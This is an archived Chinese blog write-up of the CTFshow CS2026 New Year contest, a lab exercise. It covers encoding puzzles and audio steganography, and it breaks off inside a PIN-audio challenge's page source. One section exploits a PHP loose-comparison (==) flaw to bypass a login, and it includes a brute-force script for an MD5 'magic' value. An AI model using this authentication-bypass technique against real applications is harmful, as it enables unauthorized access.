---
title: CTFSHOW-2026元旦跨年欢乐赛-CS2026(个人写的部分wp)
author: joke
blog_name: joke的小世界
blog_url: https://simple9656.github.io/
source_url: https://simple9656.github.io/2026/01/04/CTFSHOW-2026%E5%85%83%E6%97%A6%E8%B7%A8%E5%B9%B4%E6%AC%A2%E4%B9%90%E8%B5%9B-CS2026-%E4%B8%AA%E4%BA%BA%E5%86%99%E7%9A%84%E9%83%A8%E5%88%86wp
published_at: '2026-01-04'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- ctfshow
- misc
- web
summary: 二.CTFSHOW-2026元旦跨年欢乐赛-CS2026(个人写的部分wp)比赛网址：https://ctf.show/competitions/cs2026 当前积分： 1150 已解出题目数：10 还是很菜的hhh(毕竟需要AI辅助)
  1.热身签到12题目描述元旦时，我二舅姥爷给我出的密码题 压缩包里有个flag....
license: 版权归原作者所有
content_hash: sha256:a509e0ce3f3b43a3b6d8584e07d5129c9c4d5980e1aa9ecfd04264108ffd95a5
---

> **原文标题**：CTFSHOW-2026元旦跨年欢乐赛-CS2026(个人写的部分wp)
> **作者 / 博客**：joke（[joke的小世界](https://simple9656.github.io/)）
> **原文链接**：<https://simple9656.github.io/2026/01/04/CTFSHOW-2026%E5%85%83%E6%97%A6%E8%B7%A8%E5%B9%B4%E6%AC%A2%E4%B9%90%E8%B5%9B-CS2026-%E4%B8%AA%E4%BA%BA%E5%86%99%E7%9A%84%E9%83%A8%E5%88%86wp>
> **发布日期**：2026-01-04 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 二.CTFSHOW-2026元旦跨年欢乐赛-CS2026(个人写的部分wp)

比赛网址：<https://ctf.show/competitions/cs2026>

当前积分： 1150 已解出题目数：10 还是很菜的hhh(毕竟需要AI辅助)

## 1.热身签到

```
题目描述
元旦时，我二舅姥爷给我出的密码题
```

压缩包里有个flag.txt,内容是：

```
54515552545455515456547055555566545654495548554855575370515051485150515453705555545755525456537054515551515051485150515450495568
```

这样的数字特征暗示我们可能要把这些数字转换成ASCII码，但数字个数太多了，有104位，所以不妨两位一组试试，

这里解释一下原因（我表达方式不太行AI生成一下），然后把每组数字先转为十进制（其实他本身就是了），每组转成对应的ASCII码：

```
104 是一个偶数！在密码学和编码学中，“偶数长度”是一个非常强烈的信号，它暗示着数据可能是成对处理的。为什么？因为计算机中最基础的单位“字节(Byte)”经常被表示为两个十六进制数，或者其他两位一组的形式。
```

| 原始分组 | 十进制值 | 对应字符 |
| --- | --- | --- |
| 54 | 54 | 6 |
| 51 | 51 | 3 |
| 55 | 55 | 7 |
| 52 | 52 | 4 |
| 54 | 54 | 6 |
| 54 | 54 | 6 |
| 55 | 55 | 7 |
| 51 | 51 | 3 |
| 54 | 54 | 6 |
| 56 | 56 | 8 |
| 54 | 54 | 6 |
| 70 | 70 | F |
| 55 | 55 | 7 |
| 55 | 55 | 7 |
| 55 | 55 | 7 |
| 66 | 66 | B |
| 54 | 54 | 6 |
| 56 | 56 | 8 |
| 54 | 54 | 6 |
| 49 | 49 | 1 |
| 55 | 55 | 7 |
| 48 | 48 | 0 |
| 55 | 55 | 7 |
| 48 | 48 | 0 |
| 55 | 55 | 7 |
| 57 | 57 | 9 |
| 53 | 53 | 5 |
| 70 | 70 | F |
| 51 | 51 | 3 |
| 50 | 50 | 2 |
| 51 | 51 | 3 |
| 48 | 48 | 0 |
| 51 | 51 | 3 |
| 50 | 50 | 2 |
| 51 | 51 | 3 |
| 54 | 54 | 6 |
| 53 | 53 | 5 |
| 70 | 70 | F |
| 55 | 55 | 7 |
| 55 | 55 | 7 |
| 54 | 54 | 6 |
| 57 | 57 | 9 |
| 55 | 55 | 7 |
| 52 | 52 | 4 |
| 54 | 54 | 6 |
| 56 | 56 | 8 |
| 53 | 53 | 5 |
| 70 | 70 | F |
| 54 | 54 | 6 |
| 51 | 51 | 3 |
| 55 | 55 | 7 |
| 51 | 51 | 3 |
| 51 | 51 | 3 |
| 50 | 50 | 2 |
| 51 | 51 | 3 |
| 48 | 48 | 0 |
| 51 | 51 | 3 |
| 50 | 50 | 2 |
| 51 | 51 | 3 |
| 54 | 54 | 6 |
| 50 | 50 | 2 |
| 49 | 49 | 1 |
| 55 | 55 | 7 |
| 68 | 68 | D |

因此就有了一个十六进制字符串：（这里可以展开学学base16）

```
63746673686F777B68617070795F323032365F776974685F637332303236217D
```

放入随波逐流一键解密,flag就出来了：

```
ctfshow{happy_2026_with_cs2026!}
```

或者使用古法脚本：

```
def decrypt_cipher(cipher_text):
    try:
        # Step 1: 将字符串每2位切分，解析为十进制 ASCII 码，还原为中间字符串
        # 例如: "54" -> int(54) -> chr(54) -> "6"
        intermediate_hex = "".join(
            [chr(int(cipher_text[i:i+2])) for i in range(0, len(cipher_text), 2)]
        )
        print(f"中间层 Hex 字符串: {intermediate_hex}")
        # Step 2: 将中间的 Hex 字符串解码为最终明文
        # bytes.fromhex() 是 Python 处理十六进制转换的高效方法
        plaintext = bytes.fromhex(intermediate_hex).decode('utf-8')
        return plaintext
    except Exception as e:
        return f"解密过程中出错: {e}"
# 输入数据
cipher = "54515552545455515456547055555566545654495548554855575370515051485150515453705555545755525456537054515551515051485150515450495568"
# 执行解密
result = decrypt_cipher(cipher)
print(f"最终 Flag: {result}")
```

flag也是可以出的：

```
ctfshow{happy_2026_with_cs2026!}
```

## 2.cs2026问卷调查

问卷调查即可得到flag:

```
ctfshow{happy_2026}
```

## 3.SafePassword

```
题目描述
1. 根据情报，J国近年来对我国进行了持续的渗透攻击，我方技术人员经过溯源，发现某个可疑网址。

2. 该网址疑似为J国的情报组织任务分配中心，但是我方并没有拿到登陆口令，无法继续深入。

3. 已经确认嫌疑账号用户名为jcenter，此人2025年加入该组织，登陆口令未知。
```

题目附件是：

```
<?php

declare(strict_types=1);
session_start();
include "flag.php";
include "config.php";

const USER_NOT_FOUND       = 2000;
const USER_DISABLED        = 2003;
const CHANNEL_INVALID      = 2007;
const CHANNEL_EXPIRED      = 2011;
const CHANNEL_BLOCKED      = 2017;
const VERIFY_FAILED        = 2025;
const RATE_LIMITED         = 2033;
const PERMISSION_DENIED    = 2048;
const STATE_CONFLICT       = 2064;
const LENGTH_ERROR        = 0x52C0FE;

const ERROR_CODES = [
    USER_NOT_FOUND,
    USER_DISABLED,
    CHANNEL_INVALID,
    CHANNEL_EXPIRED,
    CHANNEL_BLOCKED,
    VERIFY_FAILED,
    RATE_LIMITED,
    PERMISSION_DENIED,
    STATE_CONFLICT,
    LENGTH_ERROR,
];

function ensureCsrf(): string
{
    if (!isset($_SESSION['csrf']) || !is_string($_SESSION['csrf']) || $_SESSION['csrf'] === '') {
        $_SESSION['csrf'] = bin2hex(random_bytes(16));
    }
    return $_SESSION['csrf'];
}

function requirePostCsrf(): void
{
    $csrf = $_POST['csrf'] ?? '';
    if (!is_string($csrf) || !isset($_SESSION['csrf']) || !is_string($_SESSION['csrf']) || !hash_equals($_SESSION['csrf'], $csrf)) {
        http_response_code(400);
        exit('Bad CSRF');
    }
}

function h(string $s): string
{
    return htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function isLoggedIn(): bool
{
    return isset($_SESSION['authed']) && $_SESSION['authed'] === true;
}

function inErrorCodes(int $code): bool
{
    return in_array($code, ERROR_CODES, true);
}

function buildExpectedHash($channelKey): string
{
    try{
        if (!preg_match('/[\x00-\x08\x0B\x0C\x0E-\x1F]/', $channelKey) && strlen($channelKey) < 64) {
            return md5('ctfshow:' . $channelKey . ':verify' . $secret_salt);
        }else{
            throw new RuntimeException('', LENGTH_ERROR);
        }
    }catch(Throwable $e){
        throw new RuntimeException('', VERIFY_FAILED);
    }

}

function pickErrorCode(Throwable $e): int
{
    $code = (int)$e->getCode();
    if (inErrorCodes($code)) {
        return $code;
    }
    $idx = abs((int)crc32(get_class($e) . '|' . $e->getMessage())) % count(ERROR_CODES);
    return ERROR_CODES[$idx];
}

function getExpectedHash($channelKey)
{
    try {
        return buildExpectedHash($channelKey);
    } catch (Throwable $e) {
        return pickErrorCode($e);
    }
}

$flash = '';
$flashType = 'info';

$action = $_POST['action'] ?? ($_GET['action'] ?? '');
if (!is_string($action)) {
    $action = '';
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if ($action === 'login') {
        requirePostCsrf();

        $accessKey = $_POST['access_key'] ?? '';
        $channelKey = $_POST['channel_key'] ?? '';
        $expected = getExpectedHash($channelKey);

        if (md5($accessKey) == $expected) {
            $_SESSION['authed'] = true;
            $flash = '验证通过：已解锁资料权限。';
            $flashType = 'ok';
        } else {
            $_SESSION['authed'] = false;
            $flash = '验证失败：请检查访问密钥。';
            $flashType = 'err';
        }
    } elseif ($action === 'logout') {
        requirePostCsrf();
        $_SESSION = [];
        if (ini_get('session.use_cookies')) {
            $params = session_get_cookie_params();
            setcookie(session_name(), '', time() - 42000, $params['path'], $params['domain'], (bool)$params['secure'], (bool)$params['httponly']);
        }
        session_destroy();
        session_start();
        $flash = '已退出。';
        $flashType = 'info';
    }
}

$csrf = ensureCsrf();

$flagText = '请先登陆';
if (isLoggedIn()) {
    if (isset($flag) && is_string($flag) && $flag !== '') {
        $flagText = $flag;
    } else {
        $flagText = '';
    }
}

$templatePath = __DIR__ . '/template.html';
if (!is_file($templatePath)) {
    http_response_code(500);
    exit('Template missing');
}
$html = file_get_contents($templatePath);
if ($html === false) {
    http_response_code(500);
    exit('Template read error');
}

$authed = isLoggedIn();

echo strtr($html, [
    '{{CSRF}}' => h($csrf),
    '{{AUTHED}}' => $authed ? '1' : '0',
    '{{FLAG}}' => $authed ? h($flagText) : '',
    '{{FLASH_TYPE}}' => h($flashType),
    '{{FLASH_MSG}}' => h($flash),
]);
```

![](./images/01.webp)

分析php代码,我们需要满足 index.php 中的登录条件：

```
if (md5($accessKey) == $expected) {
    $_SESSION['authed'] = true;
    // ...
}
```

这里使用了 ==（弱比较）。如果 $expected 是一个数字（整数），PHP 会尝试将 md5($accessKey) 这个字符串转换为数字进行比较。

控制 $expected 的值：
$expected 的值来自于 getExpectedHash($channelKey)。

```
function getExpectedHash($channelKey) {
    try {
        return buildExpectedHash($channelKey);
    } catch (Throwable $e) {
        return pickErrorCode($e);
    }
}
```

观察 buildExpectedHash 函数：

```
function buildExpectedHash($channelKey): string {
    try {
        if (!preg_match('/.../', $channelKey) && strlen($channelKey) < 64) {
            // 正常情况返回 md5 字符串
            return md5('ctfshow:' . $channelKey . ':verify' . $secret_salt);
        } else {
            // 如果长度 >= 64，抛出 LENGTH_ERROR
            throw new RuntimeException('', LENGTH_ERROR);
        }
    } catch(Throwable $e) {
        // 捕获所有异常（包括上面的 LENGTH_ERROR），转而抛出 VERIFY_FAILED (2025)
        throw new RuntimeException('', VERIFY_FAILED);
    }
}
```

如果我们提供的 channel_key 长度超过 64 个字符，内部 try 块会抛出异常。
 catch 块捕获后，重新抛出一个错误码为 VERIFY_FAILED（常量值为 2025）的异常。
 getExpectedHash 捕获这个新异常，调用 pickErrorCode，最终返回整数 2025。
 **结论**：只要 channel_key 长度大于 64，$expected 就会变成整数 2025。

构造 $access_key：
 现在比较变成了：

```
if (md5($accessKey) == 2025) { ... }
```

我们需要找到一个字符串 $accessKey，使得它的 MD5 值以 “2025” 开头，且第五位不是数字（即 a-f），这样 PHP 在进行弱类型转换时，会截取前面的 “2025” 将其转换为整数 2025，从而使等式成立。

例如：md5(“abc”) = “2025a…” -> 转换为数字 2025 -> 2025 == 2025 (True)。
注意：如果第五位是数字（如 “20251…”），则会被转换为 20251，不相等。

需要一个脚本计算 Access Key：

```
<?php
// 寻找 md5($str) 以 "2025" 开头且后续非数字的字符串
for ($i = 0; $i < 10000000; $i++) {
    $hash = md5((string)$i);
    if (substr($hash, 0, 4) === '2025' && !is_numeric($hash[4])) {
        echo "Found Access Key: $i \n";
        echo "Hash: $hash \n";
        break;
    }
}
?>
```

运行结果为：

```
Found Access Key: 434048
Hash: 2025a5bcb774da5ad1746af26547e357
```

php语言代码运行网址：

3v4l.org
网址：<https://3v4l.org/>
菜鸟教程在线编辑器
网址：<https://www.runoob.com/try/runcode.php?filename=helloworld&type=php>
PHP Sandbox
网址：<https://sandbox.onlinephpfunctions.com/>

在题目页面的表单中填写：

访问密钥 (access_key): 434048
保留码 (channel_key): aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
（输入由 65 个或更多字符组成的任意字符串，只要触发长度限制异常即可）这里对应了上面超过64个字符会触发异常

![](./images/02.webp)

所以flag为：

```
ctfshow{832a75ba-6f7d-4f02-97a8-d8af4f65e746}
```

## 4.HappySong

```
题目描述
鼓声也可以很燃，虽然只有两个音节
```

我对音频隐写不是很熟悉所以这题我是在AI的辅助下完成的，其实一提到常规的音频隐写，我就想到摩斯电码和二进制编码，这是我的第一反应。但怎么转换对我而言是个问题。我先用Audacity打开了这个音频文件。

这是AI对这题的回答：

![](./images/03.webp)

```
波形图（下半部分）：我们可以看到明显的“脉冲”或“节拍”。它们的时间间隔看起来是相当固定的，这意味着它不像传统的摩斯电码那样依靠“长音”和“短音”的时长来区分，而是依靠 音色/频率 来区分。
频谱图（上半部分）：这是解题的关键。请注意看每一条竖线（每一个节拍）的颜色和高度。
有些竖线颜色更亮，且频率延伸得更高（由于高频分量更多，看起来更“高”）。
有些竖线颜色较暗，频率集中在低频（看起来更“矮”）。
结论：这通常是用两种不同的鼓声（比如底鼓 Kick 和军鼓 Snare/Hi-hat）来代表摩斯电码中的“点（.）”和“划（-）”。
观察波形之间的“空隙”（Silence）。

你可以看到这些节拍是被分成一组一组的。
如果是二进制（ASCII）：通常每组会有 8 个节拍（代表 1 byte）。（也就是说节拍是固定的）
如果是摩斯电码：每组的节拍数量是不固定的（因为摩斯电码中每个字母的长度不同，例如 E 是 .，而 Q 是 --.-）。
观察你的图：
最左边第一组似乎有 4 个音，第二组有 1 个音，第三组有 4 个音……（这个属实有点为难我了，我对音符的认识如同白痴）
这验证了你的猜想：这是摩斯电码。
```

这里我让AI编写了一个脚本，来解析这个wav文件：

```
import numpy as np
from scipy.io import wavfile
from scipy.signal import find_peaks

def solve_drum_bits(file_path):
    print(f"正在分析: {file_path}")

    # 1. 读取音频
    try:
        rate, data = wavfile.read(file_path)
    except Exception as e:
        print(f"错误: {e}")
        return

    if len(data.shape) > 1: data = data.mean(axis=1) # 转单声道

    # 2. 寻找鼓点
    # 根据你的日志，间隔非常短(0.12s)，所以 distance 设小一点
    peaks, _ = find_peaks(data, distance=int(rate * 0.1), height=0.5)
    print(f"检测到 {len(peaks)} 个鼓点")

    # 3. 提取特征 (0 或 1)
    # 你的数据表明：低频~0.48，高频~0.95
    # 我们取中间值 0.7 作为分界线
    THRESHOLD = 0.7
    window_size = int(rate * 0.05)

    binary_string = ""

    print("\n开始解析二进制数据...")
    for peak in peaks:
        start = peak
        end = min(peak + window_size, len(data))
        segment = data[start:end]

        # FFT 频谱分析
        fft_res = np.fft.fft(segment)
        freqs = np.fft.fftfreq(len(segment), 1/rate)
        magnitude = np.abs(fft_res)

        # 计算高频占比 (600Hz以上)
        low_energy = np.sum(magnitude[(np.abs(freqs) < 600)])
        high_energy = np.sum(magnitude[(np.abs(freqs) >= 600)])
        total = low_energy + high_energy
        if total == 0: ratio = 0
        else: ratio = high_energy / total

        # === 核心逻辑修改 ===
        # 如果占比 > 0.7 (0.95那一档)，记为 '1'
        # 如果占比 < 0.7 (0.48那一档)，记为 '0'
        if ratio > THRESHOLD:
            binary_string += "1"
        else:
            binary_string += "0"

    print(f"提取到的二进制串 (长度{len(binary_string)}):\n{binary_string}\n")

    # 4. 尝试解码为 ASCII 字符
    # 每 8 位一组转换
    print("-" * 30)
    print("尝试方案 A (0=低音, 1=高音):")
    try:
        chars = []
        for i in range(0, len(binary_string), 8):
            byte = binary_string[i:i+8]
            if len(byte) == 8:
                chars.append(chr(int(byte, 2)))
        print("解码结果: " + "".join(chars))
    except Exception as e:
        print(f"解码出错: {e}")

    print("-" * 30)
    print("尝试方案 B (反转: 1=低音, 0=高音):")
    # 有时候题目会故意反着来，备用方案
    try:
        inverted_bin = "".join(['1' if b == '0' else '0' for b in binary_string])
        chars = []
        for i in range(0, len(inverted_bin), 8):
            byte = inverted_bin[i:i+8]
            if len(byte) == 8:
                chars.append(chr(int(byte, 2)))
        print("解码结果: " + "".join(chars))
    except Exception as e:
        print(f"解码出错: {e}")
    print("-" * 30)

if __name__ == "__main__":
    # 请确保路径正确
    solve_drum_bits(r'C:\Users\Lenovo\Desktop\ctf\drum_bits.wav')
```

运行结果为：

```
D:\py\python.exe C:\Users\Lenovo\Desktop\ctf\123.py
正在分析: C:\Users\Lenovo\Desktop\ctf\drum_bits.wav
检测到 208 个鼓点

开始解析二进制数据...
提取到的二进制串 (长度208):
0101010110011100100010111001100110001100100101111001000010001000100001001001010110001010100011001000101110100000100111101010000010010001100101101001110010011010101000001000110010010000100100011001100010000010

------------------------------
尝试方案 A (0=低音, 1=高音):
解码结果: U   
------------------------------
尝试方案 B (反转: 1=低音, 0=高音):
解码结果: ªctfshow{just_a_nice_song}
------------------------------

进程已结束，退出代码为 0
```

flag为：

```
ctfshow{just_a_nice_song}
```

至于脚本你们可以自己去研究。

## 5.SafePIN

```
题目描述
绝对安全的身份认证系统
```

这题也是音频有关的题，只不过考你的听力，把record.wav的声音与数字按下的声音对应上，输入正确顺序的PIN码就可以拿到flag.我的“听力”一向不好，所以我需要一些数据化的东西去对应。

![](./images/04.webp)

题目前端长这样，先下载record.wav,这题我依然可以用脚本处理，但是先要把每个数字对应某个频率，再与record.wav的频率去一一对应来找到频率相近的。

网页的源码是：

```
<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8"/>
  <meta name="viewport" content="width=device-width,initial-scale=1"/>
  <title>高等级身份验证识别系统</title>
  <style>
    :root{
      --bg:#07070b; --panel:#0b0b12; --txt:#e9e9ff; --muted:#9aa0c8;
      --neon1:#38bdf8; --neon2:#fb7185; --ok:#22c55e; --bad:#ef4444; --warn:#f59e0b;
    }
    *{box-sizing:border-box}
    body{
      margin:0; min-height:100vh; display:flex; align-items:center; justify-content:center;
      background: radial-gradient(900px 600px at 70% 20%, rgba(56,189,248,.08), transparent 60%),
                  radial-gradient(700px 420px at 25% 65%, rgba(251,113,133,.08), transparent 60%),
                  linear-gradient(180deg, #05050a 0%, #0a0a12 100%);
      color:var(--txt); font-family:system-ui, -apple-system, Segoe UI, Roboto, Arial;
    }
    .wrap{width:min(920px,96vw); display:grid; grid-template-columns: 1.2fr .8fr; gap:16px; padding:16px;}
    .card{border-radius:18px; background:rgba(10,10,18,.88); border:1px solid rgba(255,255,255,.06); box-shadow: 0 14px 60px rgba(0,0,0,.55); overflow:hidden;}
    .left{padding:18px;}
    .right{padding:18px; display:flex; flex-direction:column; gap:12px;}
    .title{letter-spacing:.18em; text-transform:uppercase; font-size:18px; color:#dbeafe}
    .sub{margin-top:6px; font-size:12px; color:var(--muted); line-height:1.45}
    .screen{margin-top:14px; padding:14px; border-radius:16px; background:rgba(6,6,12,.85); border:1px solid rgba(255,255,255,.06)}
    .pinRow{display:flex; justify-content:space-between; align-items:center; gap:10px;}
    .dots{display:flex; gap:8px;}
    .dot{width:12px;height:12px;border-radius:999px;border:1px solid rgba(255,255,255,.16);background:rgba(255,255,255,.06)}
    .dot.filled{background:rgba(56,189,248,.85); border-color: rgba(56,189,248,.55); box-shadow: 0 0 18px rgba(56,189,248,.25);}
    .msg{margin-top:10px; min-height:18px; font-size:12px; color:var(--muted)}
    .msg.ok{color:#bbf7d0} .msg.bad{color:#fecaca} .msg.warn{color:#fde68a}
    .kbd{margin-top:14px; display:grid; grid-template-columns:repeat(3,1fr); gap:10px;}
    .key{height:56px;border-radius:16px;border:1px solid rgba(255,255,255,.08); background:rgba(16,16,26,.72); color:rgba(233,233,255,.96); font-size:18px; cursor:pointer; transition:.15s}
    .key:hover{transform:translateY(-1px); border-color: rgba(56,189,248,.22); box-shadow: 0 0 18px rgba(56,189,248,.18)}
    .key.fn{font-size:13px; letter-spacing:.14em; text-transform:uppercase}
    .key.cancel:hover{border-color: rgba(251,113,133,.32); box-shadow: 0 0 18px rgba(251,113,133,.18)}
    .key.enter:hover{border-color: rgba(34,197,94,.22); box-shadow: 0 0 18px rgba(34,197,94,.14)}
    .box{padding:12px;border-radius:16px;background:rgba(6,6,12,.65);border:1px solid rgba(255,255,255,.06)}
    .mono{font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, "Liberation Mono","Courier New", monospace;}
    .btn{width:100%; padding:10px 12px; border-radius:14px; border:1px solid rgba(255,255,255,.08); background:rgba(255,255,255,.02); color:rgba(226,232,240,.9); cursor:pointer;}
    .btn:hover{border-color: rgba(167,139,250,.22); box-shadow:0 0 18px rgba(167,139,250,.12)}
    @media (max-width:900px){.wrap{grid-template-columns:1fr}}
  </style>
</head>
<body>
<div class="wrap">
  <div class="card left">
    <div class="title">高等级身份验证识别系统 CTFSHOW-CS2026</div>
    <div class="sub">已经拦截了嫌疑人的密码音频<span class="mono">record.wav</span> 需要还原最终 PIN。</div>

    <div class="screen">
      <div class="pinRow">
        <div class="mono" style="font-size:12px;letter-spacing:.14em;color:#cbd5e1;">PIN</div>
        <div class="dots" id="dots"></div>
      </div>
      <div class="msg warn" id="msg">加载中…</div>

      <div class="kbd" id="kbd"></div>
    </div>
  </div>

  <div class="card right">
    <div class="box">
      <div style="font-size:12px;letter-spacing:.16em;text-transform:uppercase;color:#e0f2fe;">附件</div>
      <div style="margin-top:8px;font-size:12px;color:rgba(226,232,240,.78);line-height:1.55;">
        CTFSHOW <span class="mono">CS2026</span>最终正确的密码为<span class="mono">6</span>位。
      </div>
      <div style="margin-top:10px;display:flex;gap:10px;">
        <a class="btn" id="dl" href="#" download style="text-decoration:none;display:inline-flex;align-items:center;justify-content:center;">下载 record.wav</a>
      </div>
    </div>

    <div class="box">
      <div style="font-size:12px;letter-spacing:.16em;text-transform:uppercase;color:#e0f2fe;">提示</div>
      <div style="margin-top:8px;font-size:12px;color:rgba(226,232,240,.78);line-height:1.55;">
        此题不需要爆破、扫描、竞争
      </div>
      <button class="btn" id="test" style="margin-top:10px;">依次播放 0-9（当前会话）</button>
      <button class="btn" id="clear" style="margin-top:10px;">清空输入</button>
    </div>
  </div>
</div>

<script>
(() => {
  const MAX_LEN = 6;
  const dots = document.getElementById('dots');
  const msg  = document.getElementById('msg');
  const kbd  = document.getElementById('kbd');
  const dl   = document.getElementById('dl');

  let pin = "";
  let seed = null;
  let map = null;
  const SOUND_CANCEL = 10;
  const SOUND_ENTER  = 11;

  function setMsg(t, cls="warn"){
    msg.className = "msg " + cls;
    msg.textContent = t || "";
  }
  function renderDots(){
    dots.innerHTML = "";
    for(let i=0;i<MAX_LEN;i++){
      const d = document.createElement("div");
      d.className = "dot" + (i < pin.length ? " filled" : "");
      dots.appendChild(d);
    }
  }

  const AudioCtx = window.AudioContext || window.webkitAudioContext;
  const ctx = new AudioCtx();

function sha256Hex(str){
  if (window.crypto && window.crypto.subtle && typeof window.crypto.subtle.digest === "function") {
    return window.crypto.subtle.digest("SHA-256", new TextEncoder().encode(str)).then(buf=>{
      const b = new Uint8Array(buf);
      let s=""; for(const x of b) s += x.toString(16).padStart(2,"0");
      return s;
    });
  }
  return Promise.resolve(sha256_sync_hex(str));
}

function sha256_sync_hex(ascii){
  function ror(n,x){ return (x>>>n) | (x<<(32-n)); }
  function toHex(n){ return (n>>>0).toString(16).padStart(8,"0"); }

  const K = [
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
  ];

  const msg = new TextEncoder().encode(ascii);
  const l = msg.length;

  const bitLenHi = Math.floor((l * 8) / 0x100000000);
  const bitLenLo = (l * 8) >>> 0;

  const withOne = l + 1;
  const padLen = (withOne % 64 <= 56) ? (56 - (withOne % 64)) : (56 + 64 - (withOne % 64));
  const total = l + 1 + padLen + 8;

  const bytes = new Uint8Array(total);
  bytes.set(msg, 0);
  bytes[l] = 0x80;

  const dv = new DataView(bytes.buffer);
  dv.setUint32(total - 8, bitLenHi, false);
  dv.setUint32(total - 4, bitLenLo, false);

  let h0=0x6a09e667,h1=0xbb67ae85,h2=0x3c6ef372,h3=0xa54ff53a,h4=0x510e527f,h5=0x9b05688c,h6=0x1f83d9ab,h7=0x5be0cd19;

  const w = new Uint32Array(64);

  for(let off=0; off<total; off+=64){
    for(let i=0;i<16;i++){
      w[i] = dv.getUint32(off + i*4, false);
    }
    for(let i=16;i<64;i++){
      const s0 = (ror(7,w[i-15]) ^ ror(18,w[i-15]) ^ (w[i-15]>>>3)) >>> 0;
      const s1 = (ror(17,w[i-2]) ^ ror(19,w[i-2]) ^ (w[i-2]>>>10)) >>> 0;
      w[i] = (w[i-16] + s0 + w[i-7] + s1) >>> 0;
    }

    let a=h0,b=h1,c=h2,d=h3,e=h4,f=h5,g=h6,h=h7;

    for(let i=0;i<64;i++){
      const S1 = (ror(6,e) ^ ror(11,e) ^ ror(25,e)) >>> 0;
      const ch = ((e & f) ^ (~e & g)) >>> 0;
      const t1 = (h + S1 + ch + K[i] + w[i]) >>> 0;
      const S0 = (ror(2,a) ^ ror(13,a) ^ ror(22,a)) >>> 0;
      const maj = ((a & b) ^ (a & c) ^ (b & c)) >>> 0;
      const t2 = (S0 + maj) >>> 0;

      h=g; g=f; f=e; e=(d + t1)>>>0; d=c; c=b; b=a; a=(t1 + t2)>>>0;
    }

    h0=(h0+a)>>>0; h1=(h1+b)>>>0; h2=(h2+c)>>>0; h3=(h3+d)>>>0;
    h4=(h4+e)>>>0; h5=(h5+f)>>>0; h6=(h6+g)>>>0; h7=(h7+h)>>>0;
  }

  return toHex(h0)+toHex(h1)+toHex(h2)+toHex(h3)+toHex(h4)+toHex(h5)+toHex(h6)+toHex(h7);
}

  function u32FromHex8(h8){

    const b0 = parseInt(h8.slice(0,2),16);
    const b1 = parseInt(h8.slice(2,4),16);
    const b2 = parseInt(h8.slice(4,6),16);
    const b3 = parseInt(h8.slice(6,8),16);
    return (b0 | (b1<<8) | (b2<<16) | (b3<<24)) >>> 0;
  }

  async function prng_u32(seed, tag){
    const h = await sha256Hex(seed + "|" + tag);
    return u32FromHex8(h.slice(0,8));
  }

  async function permute_0_9(seed){
    const a = [...Array(10).keys()];
    let x = await prng_u32(seed, "perm");
    for(let i=9;i>=1;i--){
      x = (Math.imul(x, 1664525) + 1013904223) >>> 0;
      const j = x % (i+1);
      [a[i], a[j]] = [a[j], a[i]];
    }
    return a;
  }

  function clamp(x, lo, hi){ return x<lo?lo:(x>hi?hi:x); }

  async function soundParams(seed, soundId){
    const x = await prng_u32(seed, "p"+soundId);
    const base = 1050 + soundId*23 + (((x & 0xff) - 128) * 0.35);
    const dur  = 0.082 + (((x >>> 8) & 0xff)/255) * 0.018;
    const pre  = 0.0018 + (((x >>> 16) & 0xff)/255) * 0.0045;
    const atk  = 0.0012 + (((x >>> 24) & 0xff)/255) * 0.0022;
    const click= 0.16 + ((x & 0xff)/255) * 0.10;
    const pan  = clamp(((soundId - 4.5)/14) + ((((x>>>8)&0xff)-128)/128)*0.03, -0.35, 0.35);
    return {base,dur,pre,atk,click,pan, soundId};
  }

  async function playSoundId(soundId){
    await ctx.resume();

    const p = await soundParams(seed, soundId);
    const now = ctx.currentTime;

    const leftGain  = clamp(1.0 - p.pan, 0.70, 1.30);
    const rightGain = clamp(1.0 + p.pan, 0.70, 1.30);
    const kDecay = 18.0 + p.soundId * 0.65;

    const osc1 = ctx.createOscillator();
    const osc2 = ctx.createOscillator();
    osc1.type = "sine";
    osc2.type = "sine";
    osc1.frequency.value = p.base;
    osc2.frequency.value = p.base * (1.0 + (p.soundId - 5) * 0.00032);

    const g = ctx.createGain();
    g.gain.setValueAtTime(0.00001, now);
    g.gain.setValueAtTime(0.00001, now + p.pre);
    g.gain.linearRampToValueAtTime(1.0, now + p.pre + p.atk);
    g.gain.setTargetAtTime(0.00001, now + p.pre + p.atk, 1.0 / kDecay);

    const noiseBuf = ctx.createBuffer(1, Math.floor(ctx.sampleRate * 0.006), ctx.sampleRate);
    {
      const d = noiseBuf.getChannelData(0);
      for(let i=0;i<d.length;i++){
        const t = i / ctx.sampleRate;
        const pulse = Math.sin(2*Math.PI*(2500 + p.soundId*37)*t + (p.soundId+1)*0.9);
        const noise = (Math.sin(2*Math.PI*(9000 + p.soundId*11)*t) + Math.sin(2*Math.PI*(12000 + p.soundId*13)*t))*0.5;
        const env = 1.0 - (t / 0.006);
